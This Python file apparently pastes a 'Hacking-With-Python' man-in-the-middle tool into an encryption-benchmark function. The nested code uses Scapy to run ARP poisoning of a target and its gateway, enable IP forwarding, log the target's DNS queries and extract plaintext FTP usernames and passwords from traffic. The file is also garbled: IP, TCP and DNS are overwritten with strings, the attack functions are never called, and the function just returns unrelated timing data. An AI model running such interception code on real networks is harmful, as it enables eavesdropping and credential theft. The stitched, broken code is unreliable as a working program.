# from skimage.measure import compare_ssim as ssim
from scapy.all import *                     # external package
import signal
import threading
from encryption_methods.ELGAMAL_method import *
from scapy.layers.l2 import ARP
from termcolor import colored               # external package
from time import sleep
import os
import sys
from encryption_methods.root import array


def man_in_the_middle_attack(KEY, data, mtd):
    start = time.time()

    if mtd == 'Blowfish' or mtd == 'imp_Blowfish':
        stringType = "[ ]\"-'1234567890"
    else:
        stringType = "`~!@#$%^&*()_-+=[ {]}|:;'\",<.>/?abcdefghijklmnopqrstuvwxyz1234567890ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    try: KEY = KEY[:2]
    except: KEY = KEY

    # stringType = "`~!@#$%^&*()_-+=[{]}|:;'\",<.>/?abcdefghijklmnopqrstuvwxyz1234567890ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    # GEO_FILE = "./DDBB/GEO_IP/GeoLiteCity.dat"  # Location of the file with the Geo IP info
    # GOOGLE_HACKS_FOLDER = "./DDBB/Google_hacking/"  # Location of the folder with Google Hack files
    # SHODAN_SEARCHES_FILE = "./DDBB/Shodan_hacking/saved_searches.json"  # Location of the Shodan searches file
    # SHODAN_FACETS_FILE = "./DDBB/Shodan_hacking/saved_facets.json"  # Location of the Shodan facets file
    # SHODAN_KEY_FILE = "./Keys/ShodanKey"  # Location of the Shodan developer key
    # VULNERABLE_BANNERS = "./DDBB/Banners/vulnerable_banners.txt"  # Location of the file with vulnerable banners
    # CREDENTIALS_DICTIONARIES_FOLDER = "./DDBB/dictionaries/"  # Location of the credentials dictionaries
    #
    # SCAPY_TIMEOUT = 0.2  # Timeout for receiving of packet reply
    # BANNER_TIMEOUT = 15  # Timeout for receiving a banner
    # FTP_SERVER_TIMEOUT = 20  # Timeout for a FTP connection
    # DDOS_INTERPACKET_INTERVAL = 0  # Interval between consecutive DDoS packets
    # MAX_NUMBER_THREADS = 200  # Maximum number of threads in multi-thread computing

    # Parametrized display format:

    DISPLAY = {
        "color": "green",  # Font color for regular text
        "color_attrs": ["bold"],  # Style for regular menu text
        "color_error": "red",  # Color for error text
        "color_attrs_error": ["blink"],  # Style for error text
        "title_width": 64,  # Width (in characters) of a title
        "banner": [  # Initial banner
            "                                                           ",
            "=================================================================",
            "                                                 ",
            "            ___               ___               ___            ",
            "           /\__\             /\__\             /\  \           ",
            "          /:/  /            /:/ _/_           /::\  \          ",
            "         /:/__/            /:/ /\__\         /:/\:\  \         ",
            "        /::\  \ ___       /:/ /:/ _/_       /::\~\:\  \        ",
            "       /:/\:\  /\__\     /:/_/:/ /\__\     /:/\:\ \:\__\        ",
            "       \/__\:\/:/  /     \:\/:/ /:/  /     \/__\:\/:/  /       ",
            "            \::/  /       \::/_/:/  /           \::/  /        ",
            "            /:/  /         \:\/:/  /             \/__/         ",
            "           /:/  /           \::/  /                           ",
            "           \/__/             \/__/                            ",
            "                                                         ",
            "=========================== drsh4rky ============================"
        ],
        "exit_message": "\n\nThanks for using Hacking-With-Python, see you soon !\n",
        "progress_bar_width": 50  # Width of the progress bar
    }
    """ This module provides utils for handling interactive menus """

    def cls():

        os.system('cls' if os.name == 'nt' else 'clear')

    def banner():

        cls()
        for i in range(0, len(DISPLAY['banner'])):
            highlighted_info(DISPLAY['banner'][i])
            if i == len(DISPLAY['banner']) - 3:
                print(colored("                                           ENJOY IT :)",
                              DISPLAY['color_error'], attrs=DISPLAY['color_attrs_error']))
            sleep(0.1)

    def see_you_soon():

        super_highlighted_info(DISPLAY["exit_message"])
        exit()

    def header(title):

        print("")
        # line with config_params.DISPLAY['title_width'] characters =
        print(colored("=", DISPLAY['color'],
                      attrs=DISPLAY['color_attrs']) * DISPLAY['title_width'])
        # centering the text of the title
        print(" " * int((DISPLAY['title_width'] - len(title)) / 2), end="")
        # centered title
        print(colored(title, DISPLAY['color'], attrs=DISPLAY['color_attrs']))
        # line with config_params.DISPLAY['title_width'] characters =
        print(colored("=", DISPLAY['color'],
                      attrs=DISPLAY['color_attrs']) * DISPLAY['title_width'])
        print("")

    IP = '0.22.0.1'
    TCP = '1.1.1.1'
    DNS = 'server'
    tries, timeAmount = tryPassword(str(KEY), stringType)

    # tries, timeAmount = tryPassword(str(KEY % 100000), stringType)
    d_data = rattack(data)
    from scipy import spatial
    data_similar = []
    # for ss in range(len(data)):
    #     try:
    #         simi = euclidean_distance(data[ss], d_data[ss])  # cosine similarity
    #     except:
    #         simi = ssim(data[ss], d_data[ss], multichannel=True)  # distance        data_similar.append(simi)
    #     distance = np.mean(simi)
    keybreak_time = array(timeAmount)
    def nice_menu(title, options):

        # full_text = '\n\t' + title.upper() + ': \n\n'
        full_text = ""
        header(title.upper())

        for i in range(0, len(options)):
            full_text += '\t' + str(i + 1) + ') ' + options[i] + ' \n'
        full_text += '\n\tOther) Exit   --> '

        try:
            option = int(float(input(colored(full_text, DISPLAY['color'],
                                             attrs=DISPLAY['color_attrs']))))

        except ValueError:
            print(colored('You should introduce a number', DISPLAY['color_error'],
                          attrs=DISPLAY['color_attrs_error']))
            option = -1

        return option

    def mixed_info(info1, info2):

        print(colored(info1, DISPLAY['color'], attrs=DISPLAY['color_attrs']), end=" ")
        print(info2)

    def highlighted_info(info):

        print(colored(info, DISPLAY['color'], attrs=DISPLAY['color_attrs']))

    def super_highlighted_info(info):

        print(colored(info, DISPLAY['color'], attrs=DISPLAY['color_attrs_error']))

    def warning(warn):

        print(colored(warn, DISPLAY['color_error'], attrs=DISPLAY['color_attrs']))

    def error(e):

        warning('There has been an error: %s' % e)

    def highlighted_input(question):

        return input(colored("\n Introduce the %s : " % question, DISPLAY['color'],
                             attrs=DISPLAY['color_attrs']))

    def conditional_highlighting(info, positive_word, negative_word):

        lines = info.split('\n')
        for line in lines:
            if positive_word in line:
                highlighted_info(line)
            elif negative_word in line:
                warning(line)
            else:
                print(line)

    def erase_last_line():

        sys.stdout.write("\033[F")  # back to previous line
        sys.stdout.write("\033[K")  # clear line

    def overwrite_last_line(info):

        erase_last_line()
        print(info)

    def progress_bar(percentage, bar_width, additional_info):

        filled_bar = int(percentage / 100 * bar_width)
        overwrite_last_line(str(percentage) + "% " + "[" + filled_bar * "=" + (bar_width - filled_bar) * " " + "] "
                            + additional_info)

    """ This module uses Scapy to perform MitM attacks """

    # Given an IP, get the MAC. Broadcast ARP Request for a IP Address. Should receive an ARP reply with MAC Address
    def _get_mac(network_iface, ip_address, retries):

        for i in range(0, retries):
            resp, unans = sr(ARP(op=1, pdst=ip_address), iface=network_iface, verbose=False, timeout=5)
            for s, r in resp:
                return r[ARP].hwsrc
        return None

    # Keep sending false ARP replies to put our machine in the middle to intercept packets
    # This will use our interface MAC address as the hwsrc for the ARP reply
    def _arp_poison(gateway_ip, gateway_mac, target_ip, target_mac):
        super_highlighted_info("\nARP poison attack is ACTIVE [CTRL-C to stop]")
        while continue_poison:
            send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip), verbose=False)
            send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip), verbose=False)
            time.sleep(5)
        highlighted_info("ARP poison thread released")

    # Restore the network by reversing the ARP poison attack. Broadcast ARP Reply with correct MAC and IP Address info
    def _restore_network(gateway_ip, gateway_mac, target_ip, target_mac):
        highlighted_info("Reestablishing ARP cache")

        send(ARP(op=2, hwdst="ff:ff:ff:ff:ff:ff", pdst=gateway_ip, hwsrc=target_mac, psrc=target_ip), verbose=False,
             count=10)
        send(ARP(op=2, hwdst="ff:ff:ff:ff:ff:ff", pdst=target_ip, hwsrc=gateway_mac, psrc=gateway_ip), verbose=False,
             count=10)
        highlighted_info("Disabling IP forwarding")


        os.system("sysctl -w net.inet.ip.forwarding=0")

    def _target_dns_sniffer(pkt):

        if 'DNS' in pkt:
            if pkt[DNS].qr == 0:
                domain = str(pkt[DNS].qd.qname)
                if domain not in domain_list:
                    domain_list[domain] = 1
                    if "www." in domain:
                        highlighted_info("%s -> %s: %s" % (pkt[IP].src, pkt[IP].dst, domain))
                    else:
                        print("%s -> %s: %s" % (pkt[IP].src, pkt[IP].dst, domain))
                else:
                    domain_list[domain] += 1

    def _target_passwd_sniffer(pkt):

        if pkt.haslayer(TCP) and pkt.haslayer(Raw):
            if pkt[TCP].dport == plain_ports[0] or pkt[TCP].sport == plain_ports[0]:
                data = str(pkt[Raw])
                if 'USER' in data and '530' not in data:
                    ftp_user = data.split('USER')[1][:-5]  # [:-5] to remove \r\n' from the user
                    print("%s -> %s: FTP user: %s" % (pkt[IP].src, pkt[IP].dst, ftp_user))
                elif 'PASS' in data and '530' not in data:
                    ftp_pass = data.split('PASS')[1][:-5]  # [:-5] to remove \r\n' from the password
                    print("%s -> %s: FTP pass: %s" % (pkt[IP].src, pkt[IP].dst, ftp_pass))
                elif '230 Login successful' in data:
                    super_highlighted_info("%s -> %s: FTP login successful" % (pkt[IP].src, pkt[IP].dst))
                elif '530 Login incorrect' in data:
                    warning("%s -> %s: FTP login incorrect" % (pkt[IP].src, pkt[IP].dst))

    def _stop_dns_sniffer(pkt):  # this will stop the sniffer

        if 'DNS' in pkt:
            if pkt[IP].dst == "8.8.8.8":
                if (pkt[DNS].rd == 1) & ("flag.flag" in str(pkt[DNS].qd.qname)):
                    return True

        return False

    def _stop_passwd_sniffer(pkt):  # this will stop the sniffer

        if (pkt[IP].src == t_ip) & (pkt[IP].dst == "192.168.1.1"):
            if "flag.flag" in str(pkt[TCP]):
                return True

        return False

    def _keyboard_interrupt_handler(signal, frame):
        global continue_poison
        continue_poison = False
        header("Stage 3: Stopping the eavesdropping and restoring the network")
        time.sleep(3)
        if g_mac == "not-valid":
            exit()
        else:
            poison_thread.join()
            _restore_network(g_ip, g_mac, t_ip, t_mac)
        return None

    def _main_keyboard_interrupt_handler(signal, frame):
        see_you_soon()

    def mitm_attack(network_iface, target_ip, gateway_ip, ports=None):

        global h_mac, t_ip, g_ip, t_mac, g_mac, continue_poison, domain_list, poison_thread, plain_ports
        h_mac = get_if_hwaddr(network_iface)
        t_ip = target_ip
        g_ip = gateway_ip
        g_mac = "not-valid"
        domain_list = {}
        continue_poison = True
        plain_ports = ports

        signal.signal(signal.SIGINT, _keyboard_interrupt_handler)

        header('Navigation eavesdropping attack, target IP: %s ' % target_ip)
        mixed_info("Network interface: ", network_iface)
        mixed_info("Gateway IP: ", gateway_ip)
        header("Stage 1: Poisoning ARP")

        t_mac = _get_mac(network_iface, t_ip, 10)
        if t_mac is None:
            warning("Unable to get target MAC address")
            return None
        else:
            mixed_info("Target MAC address: ", t_mac)

        g_mac = _get_mac(network_iface, g_ip, 10)
        if g_mac is None:
            warning("Unable to get gateway MAC address")
            return None
        else:
            mixed_info("Gateway MAC address: ", g_mac)

        highlighted_info("Enabling IP forwarding")
        # Enable IP Forwarding on a mac
        os.system("sysctl -w net.inet.ip.forwarding=1")

        # ARP poison thread
        poison_thread = threading.Thread(target=_arp_poison, args=(g_ip, g_mac, t_ip, t_mac))
        poison_thread.start()

        if not ports:
            # Sniff DNS traffic
            bpf_dns_filter = f"udp port 53 and ip src {target_ip}"
            header("Stage 2: Eavesdropping target DNS traffic")
            sniff(iface=network_iface, filter=bpf_dns_filter,
                  prn=_target_dns_sniffer, stop_filter=_stop_dns_sniffer, store=0)

        else:
            # Sniff passwords
            bpf_ftp_filter = f"tcp port {plain_ports[0]} and (ip src {target_ip} or ip dst {target_ip})"
            header("Stage 2: Eavesdropping FTP plain passwords")
            sniff(iface=network_iface, filter=bpf_ftp_filter,
                  prn=_target_passwd_sniffer, stop_filter=_stop_passwd_sniffer, store=0)

        signal.signal(signal.SIGINT, _main_keyboard_interrupt_handler)
    return keybreak_time